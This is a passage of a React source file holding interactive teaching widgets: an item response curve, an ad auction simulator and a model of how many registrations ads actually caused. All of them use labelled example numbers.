      lead="Each curve shows the chance of a right answer for students of each ability. Ability and difficulty are on the same scale: 0 is the middle, −2 is weak, +2 is strong. The numbers are examples, not values of a real test."
      controls={<>
        <Slider label="Ability of the student" value={th} min={-3} max={3} step={0.1} onChange={setTh} id="item-ability" show={(v) => fmt(v, 1)} />
        <Slider label="Difficulty of the easy question" value={bE} min={-3} max={3} step={0.1} onChange={setBE} id="item-easy" show={(v) => fmt(v, 1)} />
        <Slider label="Difficulty of the hard question" value={bH} min={-3} max={3} step={0.1} onChange={setBH} id="item-hard" show={(v) => fmt(v, 1)} />
        <Slider label="Discrimination of both" value={a} min={0.3} max={3} step={0.1} onChange={setA} id="item-disc" show={(v) => fmt(v, 1)} />
        <Legend items={[['var(--c1)', 'easy question', 'ln'], ['var(--c2)', 'hard question', 'ln']]} />
      </>}
      out={out}
      note="A simple model (two-parameter item response curve): P(right) = 1 / (1 + e^(−a(θ − b))), where θ is the ability, b the difficulty and a the discrimination. Information = a² × P × (1 − P). Real tests estimate a and b from the answers of many students, and guessing on multiple choice needs a third parameter.">
      <Plot h={260} xd={[-3, 3]} yd={[0, 1]} xl="ability of the student" yl="chance of a right answer" yf={(v) => pct(Math.abs(v) < 1e-9 ? 0 : v)} xf={(v) => (v < 0 ? '−' : '') + fmt(Math.abs(v))} label={out}>
        {({ x, y, clip }) => <g clipPath={clip}>
          <path d={path(xs.map((v) => [x(v), y(P2(v, a, bE))]))} className="item-easy" />
          <path d={path(xs.map((v) => [x(v), y(P2(v, a, bH))]))} className="item-hard" />
          <line x1={x(th)} x2={x(th)} y1={y(0)} y2={y(1)} className="item-now" />
          <circle cx={x(th)} cy={y(pE)} r="5" className="item-dot-easy" />
          <circle cx={x(th)} cy={y(pH)} r="5" className="item-dot-hard" />
        </g>}
      </Plot>
    </Bench>
  );
}

/* ------------------------------------------------------------------ auction */

const idn = (v) => Math.round(v).toLocaleString('id-ID');

function Auction() {
  const [bid, setBid] = useState(2500);
  const [q, setQ] = useState(7);
  const [slots, setSlots] = useState(2);
  const RESERVE = 500;
  const ads = [{ n: 'You (tutoring marketplace)', bid, q, you: true }, { n: 'Course chain', bid: 3000, q: 5 }, { n: 'Study app', bid: 2000, q: 8 }];
  const ranked = ads.map((d) => ({ ...d, rank: d.bid * d.q })).sort((m, n) => n.rank - m.rank);
  const rows = ranked.map((d, i) => {
    const next = ranked[i + 1];
    const price = i < slots ? Math.round(Math.min(d.bid, Math.max(RESERVE, next ? next.rank / d.q : RESERVE))) : null;
    return { ...d, pos: i < slots ? i + 1 : null, price };
  });
  const me = rows.find((r) => r.you);
  const out = me.pos ? `You get position ${me.pos} of ${slots}. Your rank score is ${idn(me.rank)} (bid × quality). You pay ${rp(me.price)} for each click, not your bid of ${rp(bid)}. For 100 clicks that is ${rp(me.price * 100)}. With ${slots === 1 ? 'one place' : 'two places'}, ${rows.filter((r) => !r.pos).map((r) => r.n).join(' and ')} ${rows.filter((r) => !r.pos).length > 1 ? 'are' : 'is'} not shown.`
    : `You are not shown: with ${slots === 1 ? 'one place' : 'two places'}, your rank score ${idn(me.rank)} is below the last winner. Raise the bid, or raise the quality of the ad and its page.`;
  return (
    <Bench id="auction" title="Who gets the ad place, and what does a click cost?"
      lead="Three advertisers want the ad places above the results for the search “math tutor”. Each gives the highest price that it will pay for a click. The platform also estimates a quality: how likely people are to click and to like the page. All numbers are examples."
      controls={<>
        <Slider label="Your highest bid for a click" value={bid} min={500} max={6000} step={100} onChange={setBid} id="auction-bid" show={rp} />
        <Slider label="Quality of your ad (1 to 10)" value={q} min={1} max={10} onChange={setQ} id="auction-quality" />
        <Choice label="Ad places on the page" value={slots} onChange={setSlots} id="auction-slots" options={[[1, 'One'], [2, 'Two']]} />
      </>}
      out={out}
      note={`A simple model of a generalized second-price auction with quality: rank = bid × quality; each winner pays the smallest price that keeps its place, (rank of the next ad) ÷ own quality, and at least a reserve of ${rp(RESERVE)}. Real platforms add more signals, change the reserve and often bid for you.`}>
      <table className="auction-table">
        <thead><tr><th>Place</th><th>Advertiser</th><th>Bid</th><th>Quality</th><th>Bid × quality</th><th>Pays for a click</th></tr></thead>
        <tbody>{rows.map((r) => <tr key={r.n} className={(r.you ? 'auction-you' : '') + (r.pos ? '' : ' auction-lost')}><td>{r.pos || 'not shown'}</td><td>{r.n}</td><td>{rp(r.bid)}</td><td>{r.q}</td><td>{idn(r.rank)}</td><td>{r.price === null ? 'nothing' : rp(r.price)}</td></tr>)}</tbody>
      </table>
      <Bars label="Rank scores" rows={rows.map((r) => [r.n, r.rank, r.you ? 'var(--c1)' : 'var(--c2)', r.pos ? 'place ' + r.pos : 'not shown'])} f={idn} />
    </Bench>
  );
}

/* ------------------------------------------------------------------ caused */

function Caused() {
  const [spend, setSpend] = useState(6);
  const [reported, setReported] = useState(120);
  const [anyway, setAnyway] = useState(60);
  const [weeks, setWeeks] = useState(6);
  const caused = Math.round(reported * (1 - anyway / 100));
  const money = spend * 1e6;
  // The test: 10 regions with ads, 10 without. Effect per region per week, and its noise.
  const N = 10, SD = 1.5;
  const delta = caused / 20 / 4.33;
  const se = SD * Math.sqrt(2 / (N * weeks));
  const r = rng(weeks * 101 + anyway * 7 + reported);
  const est = delta + se * gauss(r);
  const lo = est - 1.96 * se, hi = est + 1.96 * se;
  const found = lo > 0;
  const out = `The platform reports ${reported} registrations, so one costs ${rp(money / reported)}. The ads caused about ${caused}; the other ${reported - caused} families would have registered anyway. One caused registration costs ${caused ? rp(money / caused) : 'more than the whole budget'}. A ${weeks}-week test in 10 regions with ads and 10 without estimates ${fmt(est, 2)} extra registrations per region per week (95 % range ${fmt(lo, 2)} to ${fmt(hi, 2)}): ${found ? 'the range is above zero, so the test finds an effect.' : 'the range includes zero, so the test cannot tell the effect from chance.'}`;
  const top = Math.max(1, delta * 2.2, hi * 1.1);
  const bot = Math.min(-0.5, lo * 1.1);
  return (
    <Bench id="caused" title="How many registrations did the ads cause?"
      lead="A platform counts a registration as its own when the person saw or clicked an ad first. Some of these families would have come anyway, for example after a friend told them. All numbers are examples."
      controls={<>
        <Slider label="Ad spend in one month" value={spend} min={1} max={20} onChange={setSpend} id="caused-spend" show={(v) => rp(v * 1e6)} />
        <Slider label="Registrations that the platform reports" value={reported} min={20} max={400} step={10} onChange={setReported} id="caused-reported" />
        <Slider label="Share that would register without the ads" value={anyway} min={0} max={95} step={5} onChange={setAnyway} id="caused-anyway" show={(v) => v + ' %'} />
        <Slider label="Length of a test by region" value={weeks} min={2} max={16} onChange={setWeeks} id="caused-weeks" show={(v) => v + ' weeks'} />
      </>}
      out={out}
      note="A simple model: caused = reported × (1 − share that would come anyway). The test compares 10 regions with ads and 10 without; the noise is 1.5 registrations per region per week, and the range is the estimate ± 1.96 standard errors. The share that comes anyway is unknown until you run such a test.">
      <div className="caused-stack" role="img" aria-label={`Of ${reported} reported registrations, ${caused} were caused by the ads.`}>
        <div className="caused-bar"><i className="caused-c" style={{ width: (caused / reported) * 100 + '%' }} /><i className="caused-a" style={{ width: ((reported - caused) / reported) * 100 + '%' }} /></div>
        <Legend items={[['var(--c1)', `caused by the ads: ${caused}`], ['var(--grey)', `would come anyway: ${reported - caused}`]]} />
      </div>
      <Plot h={150} xd={[bot, top]} yd={[0, 1]} yt={null} xl="extra registrations per region per week" xf={(v) => (v < 0 ? '−' : '') + fmt(Math.abs(v), 1)} label={'Test result. ' + out} m={{ l: 14 }}>
        {({ x, y }) => <g>
          <line x1={x(0)} x2={x(0)} y1={y(0)} y2={y(1)} className="caused-zero" />
          <line x1={x(delta)} x2={x(delta)} y1={y(0.2)} y2={y(0.95)} className="caused-true" />
          <text x={x(delta) + 4} y={y(0.08)} className="caused-lab">true effect</text>
          <line x1={x(lo)} x2={x(hi)} y1={y(0.45)} y2={y(0.45)} className={found ? 'caused-ci found' : 'caused-ci'} />
          <circle cx={x(est)} cy={y(0.45)} r="5" className="caused-est" />
          <text x={x(est)} y={y(0.45) - 10} textAnchor="middle" className="caused-lab">test estimate</text>
        </g>}
      </Plot>
    </Bench>
  );
}

export default { stable: Stable, score: Score, reach: Reach, game: Game, examclock: ExamClock, item: Item, auction: Auction, caused: Caused };
